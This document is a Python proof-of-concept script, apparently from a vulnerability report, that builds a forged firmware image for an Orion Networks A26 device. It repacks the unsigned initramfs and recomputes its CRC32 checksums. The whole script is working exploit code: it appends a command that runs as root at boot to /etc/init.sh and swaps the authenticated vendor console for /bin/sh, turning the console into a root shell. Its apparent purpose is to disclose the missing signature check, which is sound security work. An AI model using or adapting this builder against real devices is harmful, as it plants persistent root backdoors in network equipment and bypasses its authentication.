#!/usr/bin/env python3
"""B09-24 - Orion Networks A26, firmware 7.0.3.5(R0203.0032) - forged `nos.img` builder.

Shows that the NOS image carries no cryptographic signature: an attacker changes the
initramfs (here: (1) one command appended to /etc/init.sh that runs as root at ::sysinit and
(2) /etc/profile's "exec ./nos_console" (the authenticated vendor CLI) replaced by /bin/sh, so
the console is a root shell), re-compresses the three containers and recomputes the plain
CRC32 values in the vendor header and the uImage header.  No secret or key is needed.

usage: forge_nos_img.py <original_nos.img> <output_nos.img> [--stale-crc] [--break-magic]
"""
import sys, struct, lzma, gzip, io, binascii, hashlib

def crc32(b):
    return binascii.crc32(b) & 0xffffffff

def parse_cpio(data):
    """newc cpio -> list of (name, hdr110, filedata)"""
    items, off = [], 0
    while off + 110 <= len(data):
        assert data[off:off + 6] == b'070701', 'bad cpio magic at %#x' % off
        f = lambda i: int(data[off + 6 + i * 8: off + 14 + i * 8], 16)
        fsize, namesize = f(6), f(11)
        name = data[off + 110: off + 110 + namesize - 1].decode('latin1')
        dstart = (off + 110 + namesize + 3) & ~3
        dend = (dstart + fsize + 3) & ~3
        if name == 'TRAILER!!!':
            break
        items.append([name, bytearray(data[off: off + 110]), data[dstart: dstart + fsize]])
        off = dend
    return items, off

def build_cpio(items):
    out = bytearray()
    for name, hdr, body in items:
        hdr = bytearray(hdr)
        nb = name.encode('latin1') + b'\0'
        assert hdr[94:102] == b'%08X' % len(nb)   # c_namesize (file names are not changed)
        hdr[54:62] = b'%08X' % len(body)          # c_filesize
        rec = bytes(hdr) + nb
        rec += b'\0' * ((-len(rec)) & 3)
        rec += body + b'\0' * ((-len(body)) & 3)
        out += rec
    t = b'TRAILER!!!\0'
    hdr = bytearray(b'070701' + b'0' * 13 * 8)
    hdr[94:102] = b'%08X' % len(t)                # c_namesize
    rec = bytes(hdr) + t
    rec += b'\0' * ((-len(rec)) & 3)
    out += rec
    out += b'\0' * (-len(out) % 512)              # zero padding, as cpio(1) writes it
    return bytes(out)

def check_cpio(data, items):
    """re-parse the rebuilt archive: every header, name and file body must be intact"""
    off, n = 0, 0
    while True:
        assert data[off:off + 6] == b'070701', 'bad cpio magic at %#x' % off
        f = lambda i: int(data[off + 6 + i * 8: off + 14 + i * 8], 16)
        fsize, namesize = f(6), f(11)
        name = data[off + 110: off + 110 + namesize - 1].decode('latin1')
        dstart = (off + 110 + namesize + 3) & ~3
        if name == 'TRAILER!!!':
            break
        assert name == items[n][0], (name, items[n][0])
        assert data[off: off + 54] == items[n][1][:54] and data[off + 62: off + 110] == items[n][1][62:], name    # header (c_filesize may differ)
        assert data[dstart: dstart + fsize] == items[n][2], name
        n += 1
        off = (dstart + fsize + 3) & ~3
    assert n == len(items), (n, len(items))
    off = (off + 110 + namesize + 3) & ~3
    assert not any(data[off:]), 'non-zero data after trailer'

# runs as root from /etc/inittab (::sysinit:/etc/init.sh)
BACKDOOR = (b'\n# --- attacker payload (B09-24 PoC): code execution as root at sysinit ---\n'
            b'echo "B09-24 PoC: attacker code ran as root at sysinit" > /tmp/b09-24-poc\n')
# the console shell that /etc/profile hands over to the authenticated vendor CLI becomes a root shell
CONSOLE_OLD, CONSOLE_NEW = b'\t./nos_console\n', b'\t/bin/sh\n'

def main():
    src, dst = sys.argv[1], sys.argv[2]
    stale = '--stale-crc' in sys.argv
    brk = '--break-magic' in sys.argv
    img = open(src, 'rb').read()
    vhdr = bytearray(img[:0x100])                # vendor header
    uh = bytearray(img[0x100:0x140])             # uImage header
    magic, hcrc, ts, size, load, ep, dcrc = struct.unpack('>IIIIIII', uh[:28])
    assert magic == 0x27051956, 'not a uImage'
    payload = img[0x140: 0x140 + size]
    assert dcrc == crc32(payload), 'uImage data CRC mismatch in source'

    # 1. LZMA kernel -> gzip initramfs cpio
    kernel = lzma.LZMADecompressor(format=lzma.FORMAT_ALONE).decompress(payload)
    OFF = 0x22b000
    assert kernel[OFF:OFF + 3] == b'\x1f\x8b\x08', 'gzip initramfs not at 0x22b000'
    bio = io.BytesIO(kernel[OFF:])
    cpio = gzip.GzipFile(fileobj=bio).read()
    gz_len = len(kernel) - OFF - (len(kernel[OFF:]) - bio.tell())   # bytes consumed
    region = len(kernel) - OFF                                       # bytes reserved in the kernel image
    items, _ = parse_cpio(cpio)

    # 2. backdoor: append one line to /etc/init.sh (run by /etc/inittab ::sysinit as root)
    hit = [it for it in items if it[0] == 'etc/init.sh']
    assert len(hit) == 1, 'etc/init.sh not found'
    orig_sh = hit[0][2]
    hit[0][2] = init_sh_new = orig_sh + BACKDOOR
    # 3. console backdoor: /etc/profile no longer execs the vendor CLI (nos_console) but /bin/sh
    hit = [it for it in items if it[0] == 'etc/profile']
    assert len(hit) == 1 and hit[0][2].count(CONSOLE_OLD) == 1, 'etc/profile: unexpected content'
    hit[0][2] = hit[0][2].replace(CONSOLE_OLD, CONSOLE_NEW)
    new_cpio = build_cpio(items)
    check_cpio(new_cpio, items)
    new_gz = gzip.compress(new_cpio, 9, mtime=0)      # must fit the initramfs area of the kernel image
    if len(new_gz) > region:
        sys.exit('new initramfs (%d) larger than the reserved kernel region (%d)' % (len(new_gz), region))

    # 3. kernel + LZMA (same LZMA1 properties as the original: lc=3 lp=0 pb=2, dict 16 MiB)
    new_kernel = kernel[:OFF] + new_gz + b'\0' * (region - len(new_gz))
    new_payload = lzma.compress(new_kernel, format=lzma.FORMAT_ALONE,
                                filters=[{'id': lzma.FILTER_LZMA1, 'preset': 9, 'dict_size': 0x02000000}])
    assert new_payload[:5] == payload[:5], 'LZMA props differ'

    # 4. uImage header: size + data CRC32 + header CRC32
    uh[12:16] = struct.pack('>I', len(new_payload))
    uh[24:28] = struct.pack('>I', crc32(new_payload))
    uh[4:8] = b'\0\0\0\0'
    uh[4:8] = struct.pack('>I', crc32(bytes(uh)))
    uimage = bytes(uh) + new_payload

    # 5. vendor header: length at 0x0c, plain CRC32 over the uImage at 0x10
    vhdr[0x0c:0x10] = struct.pack('>I', 0x10 + len(uimage))
    vhdr[0x10:0x14] = struct.pack('>I', crc32(uimage))
    if stale:
        vhdr[0x10:0x14] = img[0x10:0x14]          # deliberately leave the old value
    if brk:
        vhdr[0x60] = ord('X')                     # vendor magic 'TSc=CFE@=H=UofB'
    forged = bytes(vhdr) + uimage
    open(dst, 'wb').write(forged)

    print('source            : %s  %d bytes  sha256=%s' % (src.split("/")[-1], len(img), hashlib.sha256(img).hexdigest()))
    print('initramfs         : %d -> %d entries (etc/init.sh %d -> %d bytes), gzip %d -> %d bytes (region %d)' %
          (len(items), len(items), len(orig_sh), len(init_sh_new), gz_len, len(new_gz), region))
    print('kernel image      : %d -> %d bytes' % (len(kernel), len(new_kernel)))
    print('payload           : etc/init.sh +(%d bytes) marker command; etc/profile: "./nos_console" -> "/bin/sh"' % len(BACKDOOR))
    print('forged nos.img    : %s  %d bytes  sha256=%s' % (dst.split("/")[-1], len(forged), hashlib.sha256(forged).hexdigest()))
    print('  uImage: size=%d dcrc=%08x hcrc=%08x' % (len(new_payload), crc32(new_payload), crc32(uh[:4] + b'\0\0\0\0' + uh[8:])))
    print('  vendor hdr: name=%r [0x0c]=%d (file-16) [0x10]=%08x  crc32(uImage)=%08x  magic@0x60=%r' % (
        bytes(vhdr[:8]), struct.unpack('>I', vhdr[0x0c:0x10])[0], struct.unpack('>I', vhdr[0x10:0x14])[0],
        crc32(uimage), bytes(vhdr[0x60:0x6f])))

if __name__ == '__main__':
    main()
